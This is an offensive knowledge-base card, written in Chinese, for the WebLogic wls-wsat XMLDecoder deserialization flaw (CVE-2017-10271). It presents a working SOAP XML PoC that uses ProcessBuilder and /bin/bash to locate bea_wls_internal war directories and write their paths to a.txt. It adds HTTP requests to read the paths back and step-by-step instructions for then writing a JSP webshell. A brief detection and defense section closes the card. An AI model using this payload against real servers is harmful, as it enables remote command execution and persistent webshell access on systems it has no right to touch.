---
id: web-java-component-weblogic-wls-wsat-processbuilder-find-war-path-a-txt
title: WebLogic WLS-WSAT XMLDecoder 非默认 bea_wls_internal 路径探测：ProcessBuilder /bin/bash 执行 find $DOMAIN_HOME 找 bea_wls_internal/*/war 并 echo 路径到各 war/a.txt，再经 /bea_wls_internal/a.txt 读回
type: scenario
domain: web
path: web/java/component/weblogic
technique: weblogic-wls-wsat-processbuilder-find-domain-war-path-a-txt
tags:
- java
- weblogic
- wls-wsat
- xmldecoder
- processbuilder
- path-discovery
- cve-2017-10271
- linux
- file-write
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1470
  verified_at: '2026-12-21T13:11:28+08:00'
  notes: 已对照原文及 img06/07/08 核对：ProcessBuilder /bin/bash find $DOMAIN_HOME 枚举 bea_wls_internal/*/war 并 echo 路径到 a.txt 的 payload 与原文一致，/bea_wls_internal/a.txt 回读为按 war 即 Web 根推得的步骤（卡内已注明）；原文未给受影响版本，未设 affected_versions。
url: /docs/web/java/component/weblogic/web-java-component-weblogic-wls-wsat-processbuilder-find-war-path-a-txt/
draft: false
kb_aliases:
- WebLogic 爆出 bea_wls_internal 路径
- find $DOMAIN_HOME bea_wls_internal
- XMLDecoder ProcessBuilder 找 war 目录
- a.txt 回读 war 路径
- weblogic 非默认路径 探测
- CVE-2017-10271 路径探测
---

## 一句话结论

利用 wls-wsat 的 XMLDecoder 入口（`<work:WorkContext>` → `java.beans.XMLDecoder`，CVE-2017-3506/10271 系列）时，默认写马路径 `servers/AdminServer/tmp/_WL_internal/bea_wls_internal/9j4dqk/war/` 在非默认部署下并不存在；原文给出的 Linux 路径探测 payload 用 `java.lang.ProcessBuilder` 执行 `/bin/bash -c "find $DOMAIN_HOME -type d -name bea_wls_internal|while read f;do find $f -type d -name war;done|while read ff;do echo $ff >$ff/a.txt;done"`，把每个 bea_wls_internal 下 war 目录的绝对路径写进该目录的 `a.txt`，随后经 `http://<host>:7001/bea_wls_internal/a.txt` 读回路径，再按真实路径写入 JSP 木马。

## 原理

- **入口**：`/wls-wsat/CoordinatorPortType`（原文先 GET 该 URL 确认 Web Services 端点存在，img06 显示 WSAT10Service / CoordinatorPortType），POST `Content-Type: text/xml`，SOAP Header 的 `<work:WorkContext>` 内放 `<java version=... class="java.beans.XMLDecoder">` 脚本；XMLDecoder 按 XML 构造 `java.lang.ProcessBuilder` 的 `String[]` 参数并 `start()`（成功与否响应常为 500）。
- **payload**：`ProcessBuilder` 数组长度 3：`/bin/bash`、`-c`、`find $DOMAIN_HOME -type d -name bea_wls_internal|while read f;do find $f -type d -name war;done|while read ff;do echo $ff >$ff/a.txt;done`（原文第 4 节 payload）。`$DOMAIN_HOME` 由 WebLogic 启动脚本设置（指向域根，如 `.../user_projects/domains/base_domain`）。
- **回读**：`bea_wls_internal` 是 WebLogic 内置 Web 应用，其 war 目录即该应用的 Web 根（原文 img08：物理目录 `.../bea_wls_internal/9j4dqk/war` 下的 jsp 通过 `/bea_wls_internal/spy.jsp` 访问）。所以写进 `war/a.txt` 的路径可经 GET `/bea_wls_internal/a.txt` 读出。
- **为什么用这条**：CVE-2017-10271 的 PrintWriter 写文件必须知道 bea_wls_internal 的随机目录名（如 `9j4dqk`）与域/服务器绝对路径；`find $DOMAIN_HOME` 递归枚举可同时拿到任意域/受管服务器下所有 bea_wls_internal 的 war 路径。
- **原文语境**：「以上为默认路径，如果不是默认路径同时又是 linux 系统可用以下 payload 爆出路径」——先写默认路径 `servers/AdminServer/tmp/_WL_internal/bea_wls_internal/9j4dqk/war/a.jsp`，非默认时改用本 payload。

## 触发条件

- 目标为存在 wls-wsat XMLDecoder 入口的 WebLogic（CVE-2017-3506/10271 系列；原文未标注版本）。
- 目标为 Linux/类 Unix，环境中有 `$DOMAIN_HOME`；`find`、`while read` 可用。
- 非默认部署（不知 bea_wls_internal 的实际 war 目录），需要先定位真实路径。
- WebLogic 进程对 bea_wls_internal 的 war 目录有写权限，且 `/bea_wls_internal/` 上下文可访问。

## 利用步骤

1. GET `http://<host>:7001/wls-wsat/CoordinatorPortType` 确认 wls-wsat 端点（原文 img06 的 Web Services 页面）。
2. 构造 POST（`Content-Type: text/xml`）的 SOAP 请求，`<work:WorkContext>` 内放 ProcessBuilder XMLDecoder payload（见 PoC）。
3. 发送后（响应可能 500）payload 已执行：在每个 bea_wls_internal 的 war 目录生成 `a.txt`，内容为该 war 目录绝对路径。
4. GET `http://<host>:7001/bea_wls_internal/a.txt` 读出绝对路径。
5. 按得到的真实路径，用 PrintWriter payload 写 JSP 木马（见关联卡），访问 `/bea_wls_internal/<jsp>` 执行命令。

## PoC

```xml
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
   <soapenv:Header>
     <work:WorkContext xmlns:work="http://bea.com/2004/06/soap/workarea/">
         <java version="1.8.0_131" class="java.beans.XMLDecoder">
           <void class="java.lang.ProcessBuilder">
             <array class="java.lang.String" length="3">
               <void index="0">
                 <string>/bin/bash</string>
               </void>
               <void index="1">
                 <string>-c</string>
               </void>
               <void index="2">
                 <string>find $DOMAIN_HOME -type d -name bea_wls_internal|while read f;do find $f -type d -name war;done|while read ff;do echo $ff >$ff/a.txt;done</string>
               </void>
             </array>
           <void method="start"/></void>
         </java>
       </work:WorkContext>
     </soapenv:Header>
   <soapenv:Body/>
 </soapenv:Envelope>
```

```http
POST /wls-wsat/CoordinatorPortType HTTP/1.1
Host: <host>:7001
Content-Type: text/xml

GET /bea_wls_internal/a.txt HTTP/1.1
Host: <host>:7001
```

说明：原文 payload 的 `class` 写作 `java.beans.xmlDecoder`（大小写应为 `java.beans.XMLDecoder`，与 Java 实际类名一致）；原文只给出 payload，未附 `a.txt` 读取结果截图，读取方式是按 bea_wls_internal 的 Web 根即 war 目录推得。

## 变体与关联

- 关联 `[[web-java-component-weblogic-workcontext-xmldecoder-cve-2017-10271]]`：wls-wsat WorkContext → XMLDecoder 反序列化入口本体与 ProcessBuilder 执行链。
- 关联 `[[web-java-component-weblogic-cve-2017-10271-xmldecoder-printwriter-jsp-webshell]]`：拿到真实 war 路径后用 PrintWriter 落盘 JSP 木马。
- 关联 `[[web-java-component-weblogic-wls-wsat-jsp-upload-indirect-fetch]]`：另一条不知路径时用目标 wget 把 JSP 拉进 bea_wls_internal 的思路（需先 find 路径）。
- 变体：把 `find ... bea_wls_internal` 换成其它应用名可探测任意 Web 应用目录；写别的文件名可避免与目标已有文件冲突；Windows 上可用 `dir /s /b` 等价枚举（原文只给 Linux payload）。
- 边界：非 Unix/无 bash、shell 无 `$DOMAIN_HOME`、`/bea_wls_internal` 不可访问、war 目录只读或已打补丁时失效。

## 检测与防御

- 检测：`/wls-wsat/` 的 XML 请求体含 `ProcessBuilder`、`find $DOMAIN_HOME`、`bea_wls_internal`、`a.txt`；`bea_wls_internal` 下出现 `a.txt` 等非应用文件；Java 进程派生 `bash`/`find` 子进程。
- 防御：打 CVE-2017-10271 补丁并限制 `/wls-wsat/*`；WAF 拦截 XMLDecoder 危险类（ProcessBuilder/PrintWriter）与 WorkContext 异常 XML；监控 bea_wls_internal 等内部应用目录新增文件；WebLogic 服务账户最小权限。
